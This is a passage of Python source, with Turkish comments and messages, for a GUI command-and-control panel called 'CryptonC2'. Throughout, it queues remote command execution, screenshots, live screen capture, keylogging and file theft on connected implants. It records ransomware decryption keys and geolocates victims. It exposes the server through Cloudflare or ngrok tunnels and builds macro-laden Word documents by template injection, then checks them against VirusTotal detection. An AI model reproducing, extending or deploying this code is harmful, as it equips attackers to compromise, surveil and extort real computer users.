                        {"cmd": "screenshot", "arg": ""})
            except Exception:
                pass
            time.sleep(2.5)

    def _open_live_window(self):
        if self.live_win is not None:
            try:
                self.live_win.destroy()
            except Exception:
                pass
        win = tk.Toplevel(self.root)
        win.title("🎥 Canlı Ekran — CryptonC2")
        win.configure(bg=self.C_BG)
        win.geometry("960x560")
        lbl = ttk.Label(win, text="ilk kare bekleniyor...",
                        style="TLabel", anchor="center")
        lbl.pack(fill="both", expand=True)
        self.live_win = win
        self.live_lbl = lbl
        self.live_photo = None
        win.protocol("WM_DELETE_WINDOW", lambda: setattr(self, "live_on",
                                                         False))
        win.bind("<Destroy>", lambda e: setattr(self, "live_on", False))

    def notify_upload(self, iid, path):
        """Sunucuya dosya geldiginde (ekran goruntusu vb.) cagrilir."""
        self.log(f"📥 {iid} → {os.path.basename(path)} "
                 f"({os.path.getsize(path)} bayt)")
        if self.live_on and iid == self.live_iid and path.lower() \
                .endswith(".png"):
            self.root.after(0, lambda p=path: self._show_live(p))

    def _show_live(self, path):
        try:
            if self.live_win is None:
                return
            img = tk.PhotoImage(file=path)
            w = max(1, img.width() // 960 + (1 if img.width() % 960 else 0))
            self.live_photo = img.subsample(w, w) if w > 1 else img
            if self.live_lbl.winfo_exists():
                self.live_lbl.configure(image=self.live_photo, text="")
        except Exception as e:
            self.log(f"⚠ canlı ekran hatasi: {e}")

    def plan_job(self):
        """Zamanlanmis gorev: X saniyede bir ayni komutu tekrarlar."""
        cmd = tk.simpledialog.askstring(
            "Görev Planla", "Komut (örn: screenshot, dir, "
                            "ls C:\\Users):", parent=self.root)
        if not cmd:
            return
        sec = tk.simpledialog.askstring(
            "Aralık", "Kaç saniyede bir çalışsın?", initialvalue="60",
            parent=self.root)
        if not sec:
            return
        try:
            sec = max(5, int(sec))
        except ValueError:
            sec = 60
        iid = self._selected_implant()
        if not iid:
            return
        c = cmd.strip()
        if c.lower().startswith("ps> "):
            task = {"cmd": "ps", "arg": c[4:]}
        elif c.lower().startswith("ls "):
            task = {"cmd": "ls", "arg": c[3:]}
        else:
            task = {"cmd": "exec", "arg": c}
        self.jobs.append([iid, sec, task, time.time() + sec])
        self.log(f"⏰ ZAMANLANMIŞ GÖREV: {iid} her {sec} sn → "
                 f"'{c}'")

    def _job_ticker(self):
        while True:
            time.sleep(1)
            now = time.time()
            for job in self.jobs:
                iid, sec, task, nxt = job
                if now >= nxt:
                    with self.lock:
                        self.tasks.setdefault(iid, []).append(dict(task))
                    job[3] = now + sec

    def _ensure_cloudflared(self):
        """cloudflared yoksa GitHub'dan sessizce indirir (~/.local/bin)."""
        found = shutil.which("cloudflared")
        if found:
            return found
        local = os.path.expanduser("~/.local/bin/cloudflared")
        if os.path.exists(local):
            return local
        try:
            import platform
            arch = platform.machine().lower()
            suf = "amd64" if arch in ("x86_64", "amd64") else \
                  ("arm64" if arch in ("aarch64", "arm64") else "amd64")
            url = ("https://github.com/cloudflare/cloudflared/releases/"
                   f"latest/download/cloudflared-linux-{suf}")
            self.log(f"⬇ cloudflared indiriliyor: cloudflared-linux-{suf}")
            os.makedirs(os.path.dirname(local), exist_ok=True)
            req = urllib.request.Request(url, headers={"User-Agent":
                                                       "CryptonC2"})
            with urllib.request.urlopen(req, timeout=90) as r, \
                    open(local, "wb") as fh:
                shutil.copyfileobj(r, fh)
            os.chmod(local, 0o755)
            self.log(f"✅ cloudflared kuruldu: {local}")
            return local
        except Exception as e:
            self.log(f"❌ cloudflared indirilemedi: {e}")
            return None

    def start_cloudflare(self):
        """cloudflared quick tunnel (hesap/Token gerektirmez).
        cloudflared yoksa otomatik indirir."""
        def _run():
            try:
                cf = self._ensure_cloudflared()
                if not cf:
                    self.log("❌ cloudflared kurulamadı (internet erişimi?)")
                    return
                p = subprocess.Popen(
                    [cf, "tunnel", "--no-autoupdate", "--no-tls-verify",
                     "--url", f"https://127.0.0.1:{HTTPS_PORT}"],
                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                    text=True, encoding="utf-8", errors="replace",
                    bufsize=1)
                self.log("☁ cloudflared baslatildi, tuzel adresi bekleniyor...")
                deadline = time.time() + 30
                while time.time() < deadline:
                    line = p.stdout.readline()
                    if not line:
                        if p.poll() is not None:
                            break
                        continue
                    m = re.search(r"https://[a-z0-9-]+\.trycloudflare\.com",
                                  line)
                    if m:
                        url = m.group(0)
                        host = url.split("://", 1)[1]
                        self.tunnel = (host, 443)
                        self.root.after(0, lambda h=host:
                                        self.payload_url.set(f"{h}:443"))
                        self.log(f"☁ CLOUDFLARE TUNEL AKTIF: {url}")
                        self.log("ℹ Payload Üretici artık bu adresi kullanır "
                                 "(internetten erişim).")
                        threading.Thread(target=self._verify_tunnel,
                                         args=(host,), daemon=True).start()
                        break
                else:
                    self.log("⚠ cloudflared adresi okunamadi.")
                p.wait()
            except Exception as e:
                self.log(f"❌ cloudflare hata: {e}")
        threading.Thread(target=_run, daemon=True).start()

    @staticmethod
    def _doh_resolve(host):
        """System DNS calismazsa 1.1.1.1 DoH ile A kaydi bulur (DNS gerekmez)."""
        req = urllib.request.Request(
            f"https://1.1.1.1/dns-query?name={host}&type=A",
            headers={"accept": "application/dns-json",
                     "User-Agent": "CryptonC2"})
        with urllib.request.urlopen(req, timeout=10) as r:
            d = json.loads(r.read().decode())
        for a in d.get("Answer", []):
            if a.get("type") == 1:
                return a.get("data")
        return None

    @staticmethod
    def _https_get(ip, host, path):
        """IP'ye dogrudan baglanip SNI/Host ile HTTPS GET yapar (DNS'siz)."""
        raw = socket.create_connection((ip, 443), timeout=10)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(raw, server_hostname=host)
        s.sendall((f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
                   f"Connection: close\r\nUser-Agent: CryptonC2\r\n\r\n"
                   ).encode())
        data = b""
        while True:
            ch = s.recv(65536)
            if not ch:
                break
            data += ch
        s.close()
        return data.partition(b"\r\n\r\n")[2]

    def _verify_tunnel(self, host):
        """Tüneli disaridan test eder — once DoH+IP (system DNS'e hic
        bagimli degil), olmazsa normal yol."""
        import time as _t
        _t.sleep(2)
        try:
            ip = self._doh_resolve(host)
            if not ip:
                self.log("ℹ DoH cozumleme basarisiz (Kali DNS/internet "
                         "kisitli olabilir) — dokumani yine de deneyin: "
                         "implant WINDOWS tarafindan baglanir, Kali DNS'i "
                         "onemli degil.")
                return
            self.log(f"ℹ {host} -> {ip} (DoH)")
            body = self._https_get(ip, host, "/implant.exe")
            if len(body) > 1000:
                self.log(f"✅ TÜNEL DOĞRULANDI: https://{host}/implant.exe "
                         f"({len(body)} bayt)")
            else:
                self.log(f"⚠ tünel cevap verdi ama içerik boş "
                         f"({len(body)} bayt)")
            return
        except Exception as e:
            self.log(f"ℹ DoH yolu basarisiz ({e}) — dokumani yine deneyin: "
                     f"implant WINDOWS tarafindan baglanir, Kali DNS'i "
                     f"onemli degil.")
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        last_err = None
        for attempt in range(3):
            _t.sleep(2)
            try:
                with urllib.request.urlopen(
                        f"https://{host}:443/implant.exe", timeout=15,
                        context=ctx) as r:
                    data = r.read()
                if len(data) > 1000:
                    self.log(f"✅ TÜNEL DOĞRULANDI: https://{host}/implant.exe "
                             f"({len(data)} bayt)")
                return
            except Exception as e:
                last_err = e
        self.log(f"⚠ TÜNEL TESTİ BAŞARISIZ: {last_err} — cloudflared "
                 f"penceresini kontrol et; gerekirse butona tekrar bas.")

    def open_map(self):
        """Implantin public IP'sinden konum (ip-api) -> harita."""
        iid = self._selected_implant()
        if not iid:
            messagebox.showinfo("Bilgi", "Önce bir implant seç.")
            return
        g = self.geo.get(iid)
        if not g:
            messagebox.showinfo("Bilgi", "Bu implant icin konum henuz yok — "
                                         "public IP alinamamis olabilir.")
            return
        import webbrowser
        webbrowser.open(f"https://www.google.com/maps?q={g[0]},{g[1]}")
        self.log(f"🗺 Harita acildi: {g[2]} ({g[0]}, {g[1]})")

    def _geo_lookup(self, iid):
        info = self.implants.get(iid, {}).get("info", {})
        ip = info.get("public_ip") or ""
        if not ip:
            return
        try:
            with urllib.request.urlopen(
                    f"http://ip-api.com/json/{ip}?fields=status,city,country,"
                    f"lat,lon", timeout=6) as r:
                d = json.loads(r.read().decode())
            if d.get("status") == "success":
                self.geo[iid] = (d.get("lat"), d.get("lon"),
                                 f"{d.get('city')}, {d.get('country')}")
                self.log(f"🗺 {iid} konum: {d.get('city')}, "
                         f"{d.get('country')} ({d.get('lat')}, {d.get('lon')})"
                         f" — 'Harita' ile ac")
        except Exception:
            pass

    # ---------- beacon isleme (server thread'den cagrilir) ----------
    def handle_beacon(self, data, ip):
        iid = str(data.get("id", "?"))[:16]
        info = data.get("info", {})
        with self.lock:
            if iid not in self.implants:
                self.implants[iid] = {"info": info, "ip": ip,
                                      "last": time.time()}
                self.tasks[iid] = []
                self.root.after(0, lambda i=iid: self._on_new_implant(i))
            else:
                self.implants[iid]["last"] = time.time()
                self.implants[iid]["ip"] = ip
                if info:
                    self.implants[iid]["info"] = info
            tasks = list(self.tasks.get(iid, []))
            self.tasks[iid] = []
        # sonuclari GUI'ye aktar
        for r in data.get("results", []):
            self._handle_result(iid, r)
        self.root.after(0, self._refresh_tree)
        return tasks

    def _on_new_implant(self, iid):
        info = self.implants[iid]["info"]
        self.log(f"👤 YENİ İMPLANT BAĞLANDI: {iid} — {info.get('user')}@"
                 f"{info.get('host')} ({info.get('ip')}) "
                 f"[{info.get('os', '?')}]")
        # yeni implant otomatik secilir (islemler hemen baslayabilsin)
        try:
            self.tree.selection_set(iid)
            self.tree.see(iid)
            self.last_iid = iid
        except Exception:
            pass
        threading.Thread(target=self._geo_lookup, args=(iid,),
                         daemon=True).start()

    def _handle_result(self, iid, r):
        rtype = r.get("type")
        label, text = None, ""
        if rtype == "keylog":
            text = r.get("data", "")
            def _app():
                self.keylog_box.configure(state="normal")
                self.keylog_box.insert("end", f"[{iid}] {text}\n")
                self.keylog_box.see("end")
                self.keylog_box.configure(state="disabled")
            self.root.after(0, _app)
            self.log(f"⌨ {iid} tuş kaydi: {len(text)} karakter")
            label, text = "⌨ Tuş Kaydı", text
        elif rtype == "exec":
            label = f"▶ {r.get('cmd', 'komut')}"
            text = r.get("data", "")
            self.log(f"🧬 {iid} çıktı ({r.get('cmd', '')[:40]}): "
                     f"{text[:120]}")
        elif rtype == "dirlist":
            label = f"📂 {r.get('path', r.get('cmd', ''))}"
            text = r.get("data", "")
            self.log(f"📁 {iid} klasor listelendi")
            def _app():
                self._update_file_tree(iid, r)
            self.root.after(0, _app)
        elif rtype == "ransom":
            data = r.get("data", "")
            if "anahtar=" in data:
                self.ransom_keys[iid] = data.split("anahtar=")[-1].strip()
            label, text = "💰 Ransom", data
            self.log(f"💰 {iid} RANSOM: {data} — anahtar kaydedildi "
                     f"(🔓 Deşifre Et için hazır)")
        elif rtype == "usb":
            label, text = "📡 USB Alarmı", r.get("data", "")
            self.log(f"📡 {iid} {text}")
        else:
            label, text = "ℹ Bilgi", r.get("data", "")
            self.log(f"ℹ {iid}: {text}")
        if label is not None:
            with self.lock:
                self.outbuf.setdefault(iid, []).append((label, text))
                if len(self.outbuf[iid]) > 200:
                    self.outbuf[iid] = self.outbuf[iid][-200:]
            if self.last_iid == iid:
                self.root.after(0, self._render_out)

    def _render_out(self):
        iid = getattr(self, "last_iid", None)
        if not iid or not hasattr(self, "out_box"):
            return
        try:
            self.out_box.configure(state="normal")
            self.out_box.delete("1.0", "end")
            for label, text in self.outbuf.get(iid, []):
                self.out_box.insert("end", f"--- {label} ---\n")
                self.out_box.insert("end", f"{text}\n\n")
            self.out_box.see("end")
            self.out_box.configure(state="disabled")
        except Exception:
            pass

    def _refresh_tree(self):
        for i in self.tree.get_children():
            self.tree.delete(i)
        now = time.time()
        with self.lock:
            items = list(self.implants.items())
        for iid, c in items:
            age = int(now - c["last"])
            alive = age < 20
            info = c["info"]
            status = "🟢 bağlı" if alive else f"🟡 {age} sn sessiz"
            self.tree.insert("", "end", iid=iid,
                             values=(iid, c["ip"], info.get("user", "?"),
                                     (info.get("os", "?"))[:36],
                                     f"{age} sn önce", status),
                             tags=("live" if alive else "idle",))

    def _selected_implant(self):
        sel = self.tree.selection()
        if sel:
            self.last_iid = sel[0]
            return sel[0]
        # secim kaybolduysa son secileni kullan (islemler kesilmesin)
        return getattr(self, "last_iid", None)

    def _queue_task(self, task):
        iid = self._selected_implant()
        if not iid:
            messagebox.showinfo("Bilgi", "Önce listeden bir implant seç.")
            return None
        with self.lock:
            self.tasks.setdefault(iid, []).append(task)
        return iid

    # ---------- komut gonderme ----------
    def send_exec(self):
        cmd = self.cmd_entry.get().strip()
        if not cmd:
            return
        self.cmd_entry.delete(0, "end")
        if cmd.lower().startswith("ps> "):
            self._queue_task({"cmd": "ps", "arg": cmd[4:]})
        elif cmd.lower().startswith("download "):
            self._queue_task({"cmd": "download", "arg": cmd[9:]})
        else:
            self._queue_task({"cmd": "exec", "arg": cmd})

    def send_screenshot(self):
        if self._queue_task({"cmd": "screenshot", "arg": ""}):
            self.log("📸 ekran goruntusu gorevi kuyruğa alindi")

    def send_simple(self, action, arg):
        if self._queue_task({"cmd": action, "arg": arg}):
            self.log(f"ℹ '{action}' gorevi kuyruğa alindi")

    def ask_download(self):
        path = tk.simpledialog.askstring(
            "Dosya Çek", "Hedef makinedeki dosya yolu:",
            parent=self.root)
        if path:
            self._queue_task({"cmd": "download", "arg": path.strip()})

    def ask_fetch(self):
        path = filedialog.askopenfilename(title="Gönderilecek dosyayı seç")
        if path:
            name = os.path.basename(path)
            os.makedirs(FILES_DIR, exist_ok=True)
            shutil.copy(path, os.path.join(FILES_DIR, name))
            self._queue_task({"cmd": "fetch", "arg": name})
            self.log(f"📤 {name} dosya servis kuyruguna eklendi "
                     f"(hedef %APPDATA%\\CryptonSvc'ye indirecek)")

    def ask_ls(self):
        path = tk.simpledialog.askstring(
            "Klasör Listele", "Hedefteki klasör yolu:",
            initialvalue=self.file_path_var.get(), parent=self.root)
        if path:
            self.file_path_var.set(path)
            if self._queue_task({"cmd": "ls", "arg": path.strip()}):
                self.log(f"📂 klasor listeleme istegi: {path}")

    def browse_path(self):
        path = self.file_path_var.get().strip()
        if path and self._queue_task({"cmd": "ls", "arg": path}):
            self.log(f"📂 klasor listeleme istegi: {path}")

    def browse_up(self):
        cur = self.cur_dir.get(self._selected_implant(), "")
        if cur:
            parent = os.path.dirname(cur.rstrip("\\/")) or cur
            self.file_path_var.set(parent)
            self._queue_task({"cmd": "ls", "arg": parent})

    def on_file_open(self, event):
        iid = self._selected_implant()
        item = self.file_tree.focus()
        if not iid or not item:
            return
        p = self.row_paths.get(item)
        if p and os.path.sep or p:
            pass
        if p:
            self.file_path_var.set(p)
            self._queue_task({"cmd": "ls", "arg": p})

    def _update_file_tree(self, iid, r):
        """Implanttan gelen 'dirlist' sonucunu Dosyalar sekmesine doker."""
        cur = r.get("path", "")
        self.cur_dir[iid] = cur
        self.file_path_var.set(cur)
        for i in self.file_tree.get_children():
            self.file_tree.delete(i)
        self.row_paths.clear()
        lines = (r.get("data") or "").splitlines()
        if lines and lines[0].startswith("Klasor:"):
            lines = lines[1:]
        for line in lines[:500]:
            if "\t" not in line:
                continue
            parts = line.split("\t")
            if parts[0] == "D":
                name = parts[1]
                size = "<KLS>"
                full = os.path.join(cur, name)
                self.file_tree.insert("", "end", values=(name, "Klasör", ""),
                                      tags=("dir",))
                self.row_paths[self.file_tree.get_children()[-1]] = full
            elif parts[0] == "F":
                if len(parts) >= 3:
                    size, name = parts[1], parts[2]
                else:
                    size, name = "?", parts[1]
                self.file_tree.insert("", "end", values=(name, "Dosya",
                                                         size))
                self.row_paths[self.file_tree.get_children()[-1]] = \
                    os.path.join(cur, name)
        self.log(f"📁 {iid} klasor listelendi: {cur} "
                 f"({len(self.file_tree.get_children())} ogge)")

    def start_ngrok(self):
        """ngrok tcp tunnel baslatir ve genel adresi panele yazar."""
        ngrok = shutil.which("ngrok")
        if not ngrok:
            messagebox.showinfo(
                "ngrok yok",
                "ngrok kurulu degil.\n\n1) https://ngrok.com/download\n"
                "2) ngrok config add-authtoken <TOKEN>\n"
                "3) Bu aracta tekrar 'ngrok Tuneli'ne bas\n\n"
                "Tuzel: implant internetten Kali'ne baglanir.")
            return
        try:
            subprocess.Popen(["ngrok", "tcp", str(HTTPS_PORT)],
                             stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)
            self.log("🌍 ngrok baslatildi (tcp -> "
                     f"{HTTPS_PORT}), tuzel bilgisi aliniyor...")
        except Exception as e:
            self.log(f"❌ ngrok baslatilamadi: {e}")
            return

        def _fetch():
            time.sleep(4)
            for _ in range(10):
                try:
                    with urllib.request.urlopen(
                            "http://127.0.0.1:4040/api/tunnels",
                            timeout=5) as r:
                        data = json.loads(r.read().decode())
                    for t in data.get("tunnels", []):
                        if t.get("proto") == "tcp":
                            pub = t.get("public_url", "")  # tcp://host:port
                            addr = pub.split("://", 1)[-1]
                            host, _, port = addr.partition(":")
                            self.tunnel = (host, int(port or HTTPS_PORT))
                            self.root.after(0, lambda: self.payload_url.set(
                                f"{host}:{int(port or HTTPS_PORT)}"))
                            self.log(f"🌍 TUNEL AKTIF: {addr} -> "
                                     f"127.0.0.1:{HTTPS_PORT}")
                            self.log("ℹ Payload Uretici artik bu adresi "
                                     "kullanir — dokuman internetten "
                                     "baglanir (NGROK host + port).")
                            return
                except Exception:
                    time.sleep(2)
            self.log("⚠ ngrok API okunamadi (4040 kapali mi?)")
        threading.Thread(target=_fetch, daemon=True).start()

    def on_select_implant(self, event):
        # secim degisince o implantin gecmisi gosterilir (silinmez)
        self._render_out()

    def clear_keylog(self):
        self.keylog_box.configure(state="normal")
        self.keylog_box.delete("1.0", "end")
        self.keylog_box.configure(state="disabled")

    # ---------- payload uretimi ----------
    def generate_payload(self):
        c2 = self.payload_url.get().strip() or \
            f"{self.c2_ip.get().strip()}:{HTTPS_PORT}"
        kind = self.doc_kind.get()
        name = self.doc_name.get().strip() or None
        try:
            if self.doc_method.get() == "template" and kind == "word":
                # 1) makro sablonunu dosya servisine koy (Word ceker)
                os.makedirs(FILES_DIR, exist_ok=True)
                docgen.make_payload("word", c2, out_dir=FILES_DIR,
                                    filename="pt.dotm")
                # 2) makrosuz .docx uret (uyari banneri yok)
                path = docgen.make_docx_template_injection(
                    c2, out_dir="payloads", filename=name)
                self.log(f"⚡ ŞABLON ENJEKSİYONU: {path}")
                self.log(f"ℹ Makro şablonu hazır: {FILES_DIR}\\pt.dotm "
                         f"(Word belgeyi açınca sunucudan çeker)")
            else:
                path = docgen.make_payload(kind, c2, filename=name)
                self.log(f"🔨 Dokuman uretildi: {path}  (C2: {c2})")
            self.last_payload = path
            messagebox.showinfo("Dokuman Üretildi",
                                f"Dosya: {path}\nC2: {c2}")
        except Exception as e:
            self.log(f"❌ Dokuman uretimi hatasi: {e}")
            messagebox.showerror("Hata", str(e))

    # ---------- VirusTotal ----------
    def _vt_key(self):
        base = os.path.dirname(os.path.abspath(__file__))
        for p in (os.path.join(base, "vt_key.txt"), "vt_key.txt"):
            if os.path.exists(p):
                with open(p) as fh:
                    k = fh.read().strip()
                    if k:
                        return k
        return None

    def vt_scan_last(self):
        path = getattr(self, "last_payload", None)
        if not path or not os.path.exists(path):
            messagebox.showinfo("Bilgi", "Önce bir doküman üretin.")
            return
        key = self._vt_key()
        if not key:
            messagebox.showinfo("Bilgi", "vt_key.txt bulunamadi — "
                                         "VirusTotal API anahtarini "
                                         "vt_key.txt dosyasina yazin.")
            return
        self.vt_cancel.clear()
        threading.Thread(target=self._vt_worker, args=(path, key),
                         daemon=True).start()

    def _vt_worker(self, path, key):
        try:
            self.log(f"🔬 VirusTotal'a yukleniyor: {os.path.basename(path)}")
            boundary = "CryptonVTFormBoundary"
            with open(path, "rb") as fh:
                data = fh.read()
            body = (f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="file"; '
                    f'filename="{os.path.basename(path)}"\r\n'
                    f"Content-Type: application/octet-stream\r\n\r\n"
                    ).encode() + data + f"\r\n--{boundary}--\r\n".encode()
            req = urllib.request.Request(
                f"{VT_API_URL}/files", data=body, method="POST",
                headers={"x-apikey": key,
                         "Content-Type":
                         f"multipart/form-data; boundary={boundary}"})
            resp = urllib.request.urlopen(req, timeout=60)
            scan_id = json.loads(resp.read()).get("data", {}).get("id")
            if not scan_id:
                self.log("⚠ VT: scan id alinamadi")
                return
            self.log("⏳ VT analizi bekleniyor...")
            for _ in range(40):
                if self.vt_cancel.is_set():
                    return
                time.sleep(5)
                try:
                    req = urllib.request.Request(
                        f"{VT_API_URL}/analyses/{scan_id}",
                        headers={"x-apikey": key})
                    r = json.loads(urllib.request.urlopen(req,
                                                          timeout=30).read())
                    st = r.get("data", {}).get("attributes", {})
                    if st.get("status") == "completed":
                        stats = st.get("stats", {})
                        malicious = stats.get("malicious", 0)
                        suspicious = stats.get("suspicious", 0)
                        total = sum(stats.values())
                        sha = st.get("meta", {}).get("file_info", {}) \
                            .get("sha256", "")
                        self.log(f"🟢 VIRUSTOTAL SONUC: "
                                 f"{malicious}/{total} motor zararli "
                                 f"buldu, {suspicious} supheli")
                        self.log(f"🔗 Kanit: https://www.virustotal.com/"
                                 f"gui/file/{sha}")
                        return
                except Exception:
                    continue
            self.log("⚠ VT sonucu zaman asitine ugradi")
        except urllib.error.HTTPError as e:
            self.log(f"❌ VT hatasi: HTTP {e.code} — {e.read()[:200]}")
        except Exception as e:
            self.log(f"❌ VT hatasi: {e}")


def main():
    global APP
    root = tk.Tk()
    APP = CryptonC2App(root)
    os.makedirs(FILES_DIR, exist_ok=True)
    os.makedirs(RECEIVED_DIR, exist_ok=True)

    # arkaplanda implant tablosunu tazele
    def _ticker():
        while True:
            time.sleep(5)
            try:
                APP.root.after(0, APP._refresh_tree)
            except Exception:
                break
    threading.Thread(target=_ticker, daemon=True).start()
    threading.Thread(target=APP._job_ticker, daemon=True).start()

    root.mainloop()


if __name__ == "__main__":
    main()
